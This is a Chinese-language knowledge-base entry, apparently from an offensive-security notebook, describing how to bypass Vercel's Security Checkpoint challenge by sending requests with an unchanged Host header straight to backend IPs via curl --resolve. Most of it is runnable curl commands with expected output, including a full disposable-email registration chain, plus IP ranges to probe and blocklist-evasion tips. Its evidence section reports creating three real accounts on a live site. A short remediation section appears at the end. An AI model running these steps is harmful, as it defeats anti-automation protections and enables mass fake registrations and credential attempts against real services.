# Vercel Security Checkpoint：源站/后端 IP 直连（curl --resolve）完整绕过

> 同目标的兄弟条目 kb#27256 记录的是**换 host**（同 deployment 的 `<project>.vercel.app`）绕过；
> 本条记录的是**换目的地 IP、Host 不变**的绕过。两者是同一防护层的两个独立旁路：
> 默认部署域若已被纳入 Protection，本条仍可能成立，所以两条都要试。
>
> 文本别名提示：部分镜像/转写语料把 `Vercel` 写成 `Vecommand execution validationl`
> （"Ve**rce**l" 的 rce 被替换），搜索时用 `vercel` 或 `vecommand execution validationl` 都能命中。

## 一句话结论
Security Checkpoint 的质询策略只挂在「域名入口」这一层。**保持 Host 原样**、把该域名用
`curl --resolve <host>:443:<后端IP>` 指到同一应用的后端 IP，全部路径返回 200 且无
`x-vercel-mitigated` 头，注册 / 登录 / 业务 API 全部可直接调用 —— 反自动化 + 反批量注册的
设计目的完全失效。

## 适用面 / 判型
- 平台指纹：`server: Vercel`、`x-powered-by: Next.js`、`x-matched-path`、`x-vercel-cache`、
  `x-vercel-id`。
- 受保护基线：任意路径（含 `/`、`/login`、`/robots.txt`、`/_next/static/*`）统一
  `403` + `x-vercel-mitigated: challenge` + `x-vercel-challenge-token: 2.<ts>.60.<...>`，
  body 约 24–25KB 挑战页（统一拦截层，不是路径级差异）。
- 受影响面可以是同一站的主域 + 后台域（本例 `www.<domain>` 与 `admin.<domain>` 各有一套后端 IP）。

## 前置条件
1. 零凭据（不需要 Cookie / JWT / 账号）。
2. 取得该域名的后端 IP。常见来源：
   - DNS 历史 / 多解析器差异（同一域名在不同解析器、不同时间返回不同 A 记录）；
   - 证书记录（crt.sh）、子域枚举、前端配置里回显的绝对 URL / IP；
   - 同平台已知网段试探（本例实测段：`216.198.79.0/24`、`64.29.17.0/24`、`216.150.1.0/24`、`216.150.16.0/24`）。
3. `curl` 必须 `--noproxy '*'`（平台/企业代理会改写出口或直接 TLS 000）。
4. 注册链需要一次性邮箱（或自建 catch-all）；实测一次性域可过黑名单。

## 复现步骤（替换 HOST / ORIGIN_IP）

### 0) 基线：确认质询在位
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sS -k --noproxy '*' -m 20 -D - -o /dev/null -A "$UA" \
  "https://www.<domain>/api/plans"
```
期望：`HTTP/2 403`，`x-vercel-mitigated: challenge`，`content-length` ≈ 24700（挑战页）。
同一时刻 `/`、`/login`、`/robots.txt`、`/_next/static/...` 全部 403。

### 1) 主判据：按域名解析到后端 IP，挑战消失
```bash
curl -sS -k --noproxy '*' -A "$UA" \
  --resolve www.<domain>:443:<ORIGIN_IP> \
  "https://www.<domain>/api/plans" -w '\n%{http_code} %{size_download}\n'
```
期望：`HTTP/2 200`，无 `x-vercel-mitigated`，body 为真实业务 JSON
（本例 4004B：`{"success":true,"data":[{"id":7,"name":"ChatGPT 账号","price":"10",...}]}`）。
第二个后端 IP 用同样的方式验证，结果应一致（实测两 IP 均 200，连续 5 发无挑战头）。

### 2) 全接口面验证（证明不是某一接口的差异）
```bash
for p in /api/plans /api/announcements /api/plans/availability \
         /api/auth/send-verification /api/auth/verify-email /api/auth/signup /api/auth/login; do
  curl -sS -k --noproxy '*' -m 20 -A "$UA" \
    --resolve www.<domain>:443:<ORIGIN_IP> \
    -o /dev/null -w "$p -> %{http_code} %{size_download}\n" "https://www.<domain>$p"
done
```
期望：业务读接口 200；POST 类接口进入应用层校验（参数错时回业务 JSON，而不是 403 挑战页）。

### 3) 端到端滥用实证：完整开出真实账号
```bash
# 3.1 建一次性邮箱，取邮箱 JWT（示例 mail.tm；也可自建 catch-all）
# 3.2 后端 IP 直连发码（主域此步必然 403）
curl -sS -k --noproxy '*' -A "$UA" -X POST \
  --resolve www.<domain>:443:<ORIGIN_IP> \
  -H 'Content-Type: application/json' \
  --data '{"email":"<probe>@<disposable-domain>"}' \
  "https://www.<domain>/api/auth/send-verification"
# 期望 200 {"success":true,"message":"验证码已发送，请查收邮件","expiresInMinutes":15}

# 3.3 第三方邮箱取真码 → 3.4 verify-email → 3.5 signup → 3.6 login
curl -sS -k --noproxy '*' -A "$UA" -X POST \
  --resolve www.<domain>:443:<ORIGIN_IP> -H 'Content-Type: application/json' \
  --data '{"email":"<probe>@<disposable-domain>","code":"<REAL_CODE>"}' \
  "https://www.<domain>/api/auth/verify-email"
# 期望 200 success（错码为 400「验证码错误，还剩 N 次机会」= 校验逻辑可达）

curl -sS -k --noproxy '*' -A "$UA" -X POST \
  --resolve www.<domain>:443:<ORIGIN_IP> -H 'Content-Type: application/json' \
  --data '{"email":"<probe>@<disposable-domain>","password":"<REDACTED>","verificationCode":"<REAL_CODE>"}' \
  "https://www.<domain>/api/auth/signup"
# 期望 200 {"success":true,"message":"注册成功","data":{"user":{"id":<uid>,...}}}
```

### 4) 后台域同样绕过（但后台自身鉴权仍生效）
```bash
curl -sS -k --noproxy '*' -D - -o /dev/null -A "$UA" \
  --resolve admin.<domain>:443:<ADMIN_ORIGIN_IP> \
  "https://admin.<domain>/login"
# 期望 200 且无 x-vercel-mitigated 头
```

## 判据（缺一不算成立）
1. 主域基线：403 + `x-vercel-mitigated: challenge`，且各路径统一 403。
2. `--resolve` 到后端 IP 后：200 + **真实业务 JSON**（不是 24KB 挑战页）+ 无 mitigated 头。
3. 至少两个后端 IP 各自复现，且连续多发自稳定。
4. 端到端：发码 200 → 第三方收到真实验证码 → verify/signup 返回真实 user id。

## 阴性对照（证明差异来自入口路径而不是客户端指纹）
在同一批对照里换 Chrome/Mac/Linux UA、`curl`/`python-requests`、`--http1.1`、
`Accept: application/json`、`X-Requested-With: XMLHttpRequest`、`RSC: 1`
**经 CDN 域名**全部仍 403 —— 说明不是 UA / 协议 / 头的问题，而是「打到哪一层」的问题。

## 边界（如实，别夸大）
- 被绕过的只是**边缘质询 / 限流层**。业务鉴权正常：未登录访问
  `/api/users/orders`、`/api/notifications` 等仍是 401；后台登录后才有权限。
- 危害是「反自动化 + 反注册防护失效 → 可无限速/无质询地程序化注册、登录尝试、接口枚举」，
  不是「未授权读取他人数据」。
- 后端 IP 会变（换 deployment / 换机房即失效），落库时只作为当次观测值。

## 失败时的常见原因
| 现象 | 原因 / 处理 |
|---|---|
| 后端 IP 请求 TLS 000 / 连接被重置 | 走了代理，必须 `--noproxy '*'`；或该 IP 已下线 |
| 后端 IP 也 403 带 mitigated 头 | 该 IP 仍是质询层（不是后端），换 IP；或站方已对源站启用保护 |
| 200 但 body 是 24KB 挑战页 | 正常挑战页，**不是**绕过成功，要看业务 body |
| 200 但 content-length 很小且是 404 页 | 打到了同平台的别的 deployment，Host 与 IP 不配对 |
| admin 域 200 但全部 401 | 正常：绕的是边缘层，后台鉴权还在 |
| 发码 400「该邮箱不可用于注册」 | 一次性邮箱域被黑名单，换域 |
| 发码 429「请 60 秒后重试」 | 单邮箱 60s 频控，不是失败 |

## 修复建议
- 对所有对外 host（主域、后台域、默认部署域、preview 别名）统一启用 Protection，并在源站侧
  拒绝非边缘来源的直连（Vercel 侧开启 Deployment Protection / Trusted IPs，或把源站访问限制在边缘回源）。
- 不要依赖「域名层质询」作为唯一反自动化手段；注册链要配服务端频控、邮箱域质量校验与行为风控。

## 证据（2026-11-10 21:00~21:20 UTC）
本机 `curl --noproxy '*'` 直连，串行 5 次：
- 基线 `GET https://www.<domain>/api/plans` → 403 + `x-vercel-mitigated: challenge`，约 24.7KB 挑战页。
- `--resolve www.<domain>:443:<ORIGIN_IP>` 同路径 → 200 / 4004B 真实套餐 JSON；第二 IP 同样 200。
- `send-verification` / `verify-email` / `signup` / `login` 全 200，完整跑通「一次性邮箱发码 → 收真码 →
  注册 → 登录」，取得 3 个真实账号（user id 19026/19027/19028）与 Supabase authenticated 会话；
  带 Cookie 的 `GET /api/users/orders?page=1` → 200。
- `admin.<domain>` 同法 → `/login` 200，无挑战头。